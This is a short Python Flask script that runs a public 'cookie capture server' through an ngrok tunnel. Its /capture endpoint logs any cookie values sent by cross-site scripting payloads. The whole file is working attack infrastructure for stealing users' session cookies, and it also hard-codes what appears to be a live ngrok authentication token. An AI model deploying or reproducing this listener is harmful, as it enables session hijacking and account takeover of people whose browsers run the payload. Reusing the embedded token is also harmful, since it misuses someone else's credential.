from flask import Flask, request
from pyngrok import ngrok
from datetime import datetime

app = Flask(__name__)

# Your ngrok token
NGROK_AUTH_TOKEN = "2zBlgrpuOHUUN6lLxf5MuZ4QkWY_5eKQ2SbvVwgNNBZ7aLwVL"

@app.route('/')
def home():
    return "Cookie capture server is running. Use /capture?c=<cookie>"

@app.route('/capture')
def capture():
    cookie_data = request.args.get('c', '')
    if cookie_data:
        print(f"[{datetime.now().isoformat()}] CAPTURED COOKIE: {cookie_data}")
    else:
        print(f"[{datetime.now().isoformat()}] No cookie data received (missing 'c' param)")
    return "", 204  # No content response

if __name__ == '__main__':
    # Configure ngrok with your token
    ngrok.set_auth_token(NGROK_AUTH_TOKEN)
    
    # Start a tunnel on port 5000 (default Flask port)
    public_url = ngrok.connect(5000)
    print("=" * 60)
    print(f"✅ ngrok tunnel established")
    print(f"🔗 Public URL: {public_url}")
    print(f"📡 Capture endpoint: {public_url}/capture?c=COOKIE_VALUE")
    print("=" * 60)
    print("Waiting for incoming XSS payloads...")
    print("(Press Ctrl+C to stop)\n")
    
    # Run Flask server
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
